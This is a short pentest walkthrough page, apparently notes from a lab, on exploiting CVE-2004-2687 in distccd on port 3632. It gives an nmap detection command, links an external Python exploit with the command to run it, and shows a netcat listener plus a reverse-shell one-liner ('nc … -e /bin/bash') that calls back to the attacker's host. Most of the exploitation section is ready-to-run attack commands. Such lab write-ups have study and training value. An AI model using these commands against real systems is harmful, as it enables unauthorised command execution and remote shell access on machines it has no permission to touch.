---
icon: gears
description: distcc CVE-2004-2687 validation and remote command execution with Nmap, Python exploit code, and reverse shells.
layout:
  description:
    visible: false
---

# distcc - 3632

> Distcc is a tool for speeding up the compilation process by using unused resources of other computers on the network. When configured on a machine, it can distribute its compilation tasks to other systems running the distccd daemon and having a compatible compiler.

#### Vulnerability identified

distccd version 4.2.4 listens on port 3632 and is vulnerable to CVE-2004-2687. This vulnerability allows an attacker to execute arbitrary commands with the privileges of the user the daemon is running under (often an unprivileged user, but this can vary depending on configuration).

#### Vulnerability check

Confirm the vulnerability with the following Nmap script:

```bash
nmap -p 3632 10.10.10.3 --script distcc-cve2004-2687
```

The result indicates that the server is indeed vulnerable.

<figure><img src="../.gitbook/assets/image (2654).png" alt=""><figcaption></figcaption></figure>

### Exploitation

#### Running a Python script

Exploit the vulnerability with the following Python script:

{% embed url="https://github.com/angelpimentell/distcc_cve_2004-2687_exploit" %}

```bash
python3 main.py -i 10.10.10.3 -p 3632
```

This allows arbitrary command execution on the target machine.

<figure><img src="../.gitbook/assets/image (2655).png" alt=""><figcaption></figcaption></figure>

#### Running a reverse shell

Listen on port 443:

```bash
nc -nlvp 443
```

Run the following command from the target machine to establish the connection:

```bash
nc 10.10.14.26 443 -e /bin/bash
```

<figure><img src="../.gitbook/assets/image (2656).png" alt=""><figcaption></figcaption></figure>
